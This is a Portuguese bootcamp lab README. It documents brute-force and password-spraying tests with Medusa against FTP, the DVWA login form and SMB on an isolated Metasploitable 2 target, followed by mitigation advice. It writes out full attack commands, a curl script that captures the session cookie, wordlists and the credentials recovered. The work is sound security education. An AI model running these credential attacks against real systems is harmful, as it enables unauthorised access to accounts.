# 🛡️ Simulação de Testes de Força Bruta com Medusa e Kali Linux

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-v2.3-B22222?style=for-the-badge&logo=gnu-bash&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-Network_Scan-0E83CD?style=for-the-badge&logo=wireshark&logoColor=white)
![Metasploitable 2](https://img.shields.io/badge/Metasploitable_2-Target_Lab-1E1E1E?style=for-the-badge&logo=linux&logoColor=FCC624)
![DVWA](https://img.shields.io/badge/DVWA-Web_Pentest-D9534F?style=for-the-badge&logo=owasp&logoColor=white)
![SMB & FTP](https://img.shields.io/badge/Protocolos-FTP_%7C_HTTP_%7C_SMB-2E7D32?style=for-the-badge)
![Santander Open Academy](https://img.shields.io/badge/Santander_Cibersegurança-EC0000?style=for-the-badge)
![DIO Bootcamp](https://img.shields.io/badge/DIO-0073E6?style=for-the-badge)

Projeto prático desenvolvido para o desafio do bootcamp [**Santander Cibersegurança do Zero à Prática**](https://app.santanderopenacademy.com/pt-BR/program/ciberseguranca-do-zero-a-pratica) da [**Digital Innovation One (DIO)**](https://www.dio.me/). O repositório documenta a montagem de um laboratório virtualizado isolado, a criação de wordlists personalizadas, a auditoria de autenticação em serviços legados e aplicações web (FTP, DVWA e SMB), o diagnóstico e tratamento de falsos positivos e as medidas de mitigação recomendadas.

> **⚠️ Aviso Legal:** Todos os testes, comandos e evidências registrados neste repositório foram realizados exclusivamente em ambiente virtualizado, isolado (rede *Host-Only*) e controlado para fins estritamente educacionais e de estudo em segurança defensiva.

---

## 📁 Estrutura do Repositório

```text
dio-simulacao-brute-force-medusa/
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
└── images/
    ├── 1-testedeconexaocomalvo.png
    ├── 2-scanNMP_Resultadoportasopen.png
    ├── 3-Wordlists1e8.png
    ├── 4-Medusauserelogin_FTP.png
    ├── 5-acessoaoFTP_medusa.png
    ├── 6-medusa_SITEDVWA.png
    ├── 7-Medusa_DVWA.png
    ├── MedusaDVWASUCESSO_erro.png
    ├── MedusaDVWASUCESSOphpsessid.png
    ├── enum4linux.png
    ├── listadorelatorioenum4.png
    ├── WordlistsSBM.png
    ├── ataquemesdusasmbnt.png
    └── resultadoataqueSMBC.png
```
---

## 🏗️ 1. Ambiente com Kali Linux e Metasploitable 2

Para garantir total isolamento do tráfego de auditoria em relação à rede física, ambas as máquinas virtuais foram configuradas no VirtualBox com adaptador de rede em modo **Host-Only (Rede Exclusiva de Hospedeiro)**:

| Componente | Sistema Operacional | Endereço IP | Função no Laboratório |
| :--- | :--- | :--- | :--- |
| **Estação de Auditoria** | Kali Linux | Rede Host-Only | Reconhecimento de portas e testes de autenticação |
| **Alvo Vulnerável** | Metasploitable 2 / DVWA | `192.168.56.101` | Hospedagem de serviços vulneráveis (FTP, HTTP, SMB) |

### Alcançando a Máquina Vulnerável no Metasploitable 2
Antes de iniciar qualquer varredura, a conectividade ICMP entre o Kali Linux e o alvo foi validada com `ping -c 3 192.168.56.101` (0% de perda de pacotes e latência média de `0.693 ms`):


<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/1-testedeconexaocomalvo.png?raw=true" alt="Teste de Conexão com o Alvo" width="850">


### Reconhecimento de Serviços com Nmap
Com a comunicação confirmada, foi executada a enumeração de portas e versões de serviços (`nmap -sV -p 21,22,80,445,139 192.168.56.101`), identificando os vetores ativos:
* **21/tcp (`open`):** `vsftpd 2.3.4` (FTP)
* **22/tcp (`open`):** `OpenSSH 4.7p1` (SSH)
* **80/tcp (`open`):** `Apache httpd 2.2.8` (HTTP / DVWA)
* **139/tcp e 445/tcp (`open`):** `Samba smbd 3.X - 4.X` (SMB / NetBIOS)

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/2-scanNMAP_Resultadoportasopen.png?raw=true" alt="Scan Nmap Portas Abertas" width="850">

---

## 📂 2. Criação de Wordlists (`users.txt` e `pass.txt`)

Para executar testes rápidos, controlados e sem sobrecarga nas máquinas virtuais, foram criadas duas listas enxutas contendo credenciais padrão de laboratório e contas de controle para validação de falsos positivos:

* **`wordlists/users.txt`:** `user`, `msfadmin`, `admin`, `nadmin`, `root`, `cavaki`
* **`wordlists/pass.txt`:** `123456`, `ppassword`, `password`, `admin`, `msfadmin`, `admin5639`

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/3-Wordlists1e8.png?raw=true" alt="Construção das Wordlists" width="850">


## 🔍 3. Cenários de Ataque e Validação de Acesso

### Cenário A — Força Bruta no Serviço FTP (Porta 21)
* **Análise:** Protocolo legado que trafega credenciais em texto claro (*cleartext*) e não aplica bloqueio progressivo por tentativas falhas consecutivas.
* **Execução (`Medusa`):**
  `medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6`
* **Resultado:** O Medusa identificou a credencial válida `msfadmin` / `msfadmin` (`[SUCCESS]`):

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/4-Medusauserelogin_FTP.png?raw=true" alt="Construção das Wordlists" width="850">


* **Validação de Acesso:** O acesso foi confirmado conectando diretamente ao servidor via cliente FTP (`ftp 192.168.56.101`), obtendo a resposta `230 Login successful.`:

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/5-acessoaoFTP_medusa.png?raw=true" alt="Construção das Wordlists" width="850">

### Cenário B — Ataques de Força Bruta em Formulários de Login Web (DVWA — Porta 80)

#### 1. Inspeção do Formulário e Parâmetros HTTP
Utilizando o *DevTools* do navegador (`Network` > `Request` > `Form data`), foram mapeados os campos exatos enviados pelo formulário do DVWA (`username`, `password` e `Login=Login`), bem como o comportamento de redirecionamento `HTTP 302`:

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/6-medusa_SITEDVWA.png?raw=true" alt="Construção das Wordlists" width="850">


#### 2. Diagnóstico de Falsos Positivos e Limitações do Medusa
Durante os testes iniciais na aplicação web, foram identificados dois comportamentos críticos do **Medusa v2.3**:
1. **Incompatibilidade de módulo (`-M http` vs. `-M web-form`):** O módulo `-M http` destina-se à autenticação *HTTP Basic Auth*. Ao passar parâmetros de formulário web (`PAGE:`, `FORM:`, `FAIL=`), o Medusa gera `WARNING: Invalid method`, ignora as regras de negação e marca **todas** as combinações como `[SUCCESS]` (falso positivo generalizado, incluindo usuários inexistentes como `cavaki`).
2. **Redirecionamentos `HTTP 302` e Sessão (`PHPSESSID`):** O módulo `-M web-form` não segue redirecionamentos `302 Found` automaticamente. Sem um cookie de sessão válido (`PHPSESSID`) e o nível configurado como `security=low`, o servidor redireciona todas as requisições para `login.php`, gerando erro `302` ou falsos positivos.

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/7-Medusa_DVWA.png?raw=true" alt="Construção das Wordlists" width="850">

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/MedusaDVWASUCESSO_erro.png?raw=true" alt="Construção das Wordlists" width="850">

#### 3. Solução Técnica: Automação de Sessão (`curl`) + Módulo `web-form`
Para eliminar os falsos positivos e auditar corretamente o endpoint de Brute Force do DVWA (`/dvwa/vulnerabilities/brute/index.php`), o fluxo foi estruturado em duas etapas:

1. **Captura automatizada do `PHPSESSID` via `curl`:**
   * `curl -s -c cookies.txt "http://192.168.56.101/dvwa/login.php" > /dev/null`
   * `TOKEN=$(curl -s -b cookies.txt "http://192.168.56.101/dvwa/login.php" | grep -oP "user_token' value='\K[^']+")
curl -s -L -b cookies.txt -c cookies.txt -d "username=admin&password=password&Login=Login&user_token=$TOKEN" "http://192.168.56.101/dvwa/login.php" > /dev/null`
   * `curl -s -L -b cookies.txt -c cookies.txt -d "username=admin&password=password&Login=Login&user_token=$TOKEN" "http://192.168.56.101/dvwa/login.php" > /dev/null`
   * `PHPSESSID=$(grep PHPSESSID cookies.txt | awk '{print $7}')`
   * `echo "Seu PHPSESSID válido é: $PHPSESSID"`
   * `curl -I -b "PHPSESSID=$PHPSESSID; security=low" "http://192.168.56.101/dvwa/vulnerabilities/brute/index.php" | head -n 1`

2. **Validação `HTTP 200 OK` e execução precisa com `-M web-form`:**
   * `medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/index.php" -m FORM-DATA:"get?username=&password=&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m CUSTOM-HEADER:"Cookie: PHPSESSID=$PHPSESSID; security=low" -t 6`

* **Resultado Final:** Sem nenhum falso positivo, o Medusa isolou exclusivamente a credencial real `admin` / `password` (`[SUCCESS]`):

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/MedusaDVWASUCESSOphpsessid.png?raw=true" alt="Sucesso DVWA com PHPSESSID e Web-Form" width="850">

---

### Cenário C — Ataque em Cadeia: Enumeração SMB e Password Spraying (Portas 139/445)

#### 1. Simulando um Cenário Corporativo Mal Configurado (`enum4linux`)
Em servidores Samba que permitem sessões nulas (*Null Sessions*, com `Username: ''` e `Password: ''`), é possível consultar informações internas do domínio/workgroup e enumerar contas sem autenticação prévia:
* **Execução:** `enum4linux -a 192.168.56.101 | tee enum4_output.txt`

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/enum4linux.png?raw=true" alt="Enumeração SMB com enum4linux" width="850">

* **Extração de Usuários via RID Cycling:** A técnica de *RID Cycling* revelou contas de sistema/serviço (`postgres`, `mysql`, `tomcat55`, `ftp`, `proftpd`, `sshd`, `telnetd`, `www-data`, `root`) e contas interativas válidas (`msfadmin`, `user`, `service`):

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/listadorelatorioenum4.png?raw=true" alt="Relatório de Usuários Enumerados via enum4linux" width="850">

#### 2. Criando uma Lista Direcionada de Usuários e Senhas (`Password Spraying`)
Para evitar ruído excessivo e bloqueio de contas (*Account Lockout*), foram criadas duas listas enxutas e direcionadas para *Password Spraying* (testar poucas senhas comuns contra os usuários reais identificados):
* **Usuários alvo (`smb_users.txt`):** `user`, `msfadmin`, `admin` (e `service`)
* **Senhas comuns (`senhas_spray.txt`):** `123456`, `admin`, `msfadmin`, `Welcome123`

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/WordlistsSBM.png?raw=true" alt="Criação das Wordlists SMB" width="850">

#### 3. Executando Password Spraying com Medusa (`-M smbnt`)
Utilizando o módulo `-M smbnt` com controle de threads (`-t 2 -T50`), o Medusa validou a combinação `msfadmin` / `msfadmin` com permissão administrativa no compartilhamento `ADMIN$`:
* **Execução:** `medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T50`
* **Resultado:** `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/ataquemesdusasmbnt.png?raw=true" alt="Password Spraying SMB com Medusa" width="850">

#### 4. Testando o Acesso Utilizando `smbclient`
Com a credencial obtida, realizou-se a autenticação no serviço Samba 3.0.20-Debian (`WORKGROUP\msfadmin`), confirmando a enumeração dos compartilhamentos disponíveis (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e o diretório pessoal `msfadmin`):
* **Execução:** `smbclient -L //192.168.56.101 -U msfadmin`

<img src="https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa/blob/main/images/resultadoataqueSMBC.png?raw=true" alt="Validação de Compartilhamentos com smbclient" width="850">

---

## 🛡️ 4. Medidas de Mitigação e Hardening

Para proteger ambientes corporativos reais contra os vetores analisados neste laboratório, recomendam-se as seguintes contramedidas:

1. **Bloqueio e Limitação de Tentativas (Rate Limiting):**
   * Implementação do **Fail2Ban** no Linux para banir temporariamente endereços IP após `N` falhas consecutivas de autenticação.
   * Políticas de *Account Lockout* no Active Directory / Samba (calibradas para mitigar ataques sem causar negação de serviço por bloqueio em massa).
2. **Autenticação Multifator (MFA):**
   * Exigir um segundo fator de autenticação reduz drasticamente o impacto de credenciais fracas ou vazadas.
3. **Substituição de Protocolos Inseguros:**
   * Desativar FTP puro em favor de **SFTP** ou **FTPS**, priorizando autenticação por chaves criptográficas em vez de senhas.
4. **Hardening do Serviço SMB:**
   * Bloquear sessões anônimas (`restrict anonymous = 2` no `smb.conf`) para impedir a enumeração prévia de usuários e exigir assinatura digital de pacotes (`server signing = mandatory`).
5. **Proteção em Aplicações Web:**
   * Implementação de **CAPTCHA** após falhas sucessivas, tokens anti-CSRF renovados por requisição, *throttling* por IP/sessão e Web Application Firewall (WAF).
6. **Monitoramento e Detecção (SIEM):**
   * Centralização de logs (`/var/log/auth.log`, logs do Apache/Nginx e eventos de logon SMB) para gerar alertas automáticos diante de picos de falha de autenticação.

---

## 👨‍💻 Autor
Desenvolvido por **Sidney Pereira da Silva**.

Laboratório prático desenvolvido com 🛡️ e foco em segurança ofensiva/defensiva durante o bootcamp *[**Santander Cibersegurança do Zero à Prática**](https://app.santanderopenacademy.com/pt-BR/program/ciberseguranca-do-zero-a-pratica) da [**Digital Innovation One (DIO)**](https://www.dio.me/).

[![LinkedIn](https://img.shields.io/badge/LinkedIn-0077B5?style=flat&logo=linkedin&logoColor=white)](https://www.linkedin.com/in/sidneypsilva)
[![GitHub](https://img.shields.io/badge/GitHub-100000?style=flat&logo=github&logoColor=white)](https://github.com/sidneypsilva/dio-simulacao-brute-force-medusa)
